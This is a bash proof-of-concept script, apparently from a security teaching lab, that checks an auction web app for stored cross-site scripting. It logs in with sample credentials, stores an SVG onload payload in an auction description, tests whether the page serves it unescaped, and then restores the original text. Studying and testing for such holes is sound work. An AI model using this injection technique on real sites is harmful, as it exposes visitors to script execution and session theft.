#!/usr/bin/env bash
# PoC #3 — Stored XSS in auction description (rendered with |safe)
# Succeeds on the vulnerable edition, fails on the secure edition.
# MUTATING: edits auction 101's description, then AUTO-RESTORES it.
set -u
BASE_URL="${BASE_URL:-http://127.0.0.1:5000}"
USER="${XSS_USER:-andreas}"      # seller/admin of auction 101
PASS="${XSS_PASS:-Student123!}"
AID="${XSS_AUCTION:-101}"
JAR="$(mktemp)"
MARKER="STORED_XSS_EXECUTED"
# Harmless DOM write; proves the handler runs in the viewer's browser.
PAYLOAD="<svg onload=\"document.body.insertAdjacentHTML('afterbegin','<h2 id=xss-proof>${MARKER}</h2>')\"></svg>"

cleanup() { rm -f "$JAR"; }
trap cleanup EXIT

echo "== PoC #3 Stored XSS =="
echo "Target: $BASE_URL/auctions/$AID"

echo "[1] Logging in as $USER ..."
curl -s -c "$JAR" "$BASE_URL/login" --data "username=$USER&password=$PASS" -o /dev/null

# Save the current auction fields so we can restore the description afterwards.
edit_page="$(curl -s -b "$JAR" "$BASE_URL/auctions/$AID/edit")"
ORIG_DESC="$(printf '%s' "$edit_page" | sed -n 's/.*name="description"[^>]*>\(.*\)<\/textarea>.*/\1/p' | head -1)"
TITLE="$(printf '%s' "$edit_page" | sed -n 's/.*name="title"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
PRICE="$(printf '%s' "$edit_page" | sed -n 's/.*name="starting_price"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
ENDS="$(printf '%s' "$edit_page" | sed -n 's/.*name="ends_at"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
: "${TITLE:=Laptop HP}" "${PRICE:=150.00}" "${ENDS:=2030-12-31T23:59}"

restore() {
  echo "[*] Restoring original description of auction $AID ..."
  curl -s -b "$JAR" "$BASE_URL/auctions/$AID/edit" \
    --data-urlencode "title=$TITLE" \
    --data-urlencode "description=${ORIG_DESC:-Used HP laptop in good condition.}" \
    --data-urlencode "starting_price=$PRICE" \
    --data-urlencode "ends_at=$ENDS" \
    --data-urlencode "is_public=1" -o /dev/null
}
trap 'restore; cleanup' EXIT

echo "[2] Storing XSS payload as the description ..."
curl -s -b "$JAR" "$BASE_URL/auctions/$AID/edit" \
  --data-urlencode "title=$TITLE" \
  --data-urlencode "description=$PAYLOAD" \
  --data-urlencode "starting_price=$PRICE" \
  --data-urlencode "ends_at=$ENDS" \
  --data-urlencode "is_public=1" -o /dev/null

echo "[3] Fetching the detail page as a viewer ..."
detail="$(curl -s "$BASE_URL/auctions/$AID")"

if echo "$detail" | grep -q "<svg onload="; then
  echo "RESULT: VULNERABLE — the payload is served as raw, executable HTML."
  echo "        A real browser runs the onload handler and injects '$MARKER'."
  VERDICT=0
elif echo "$detail" | grep -q "&lt;svg onload="; then
  echo "RESULT: NOT VULNERABLE — the payload is HTML-escaped and shown as text (secure)."
  VERDICT=1
else
  echo "RESULT: inconclusive — payload not found in the response."
  VERDICT=2
fi
exit $VERDICT
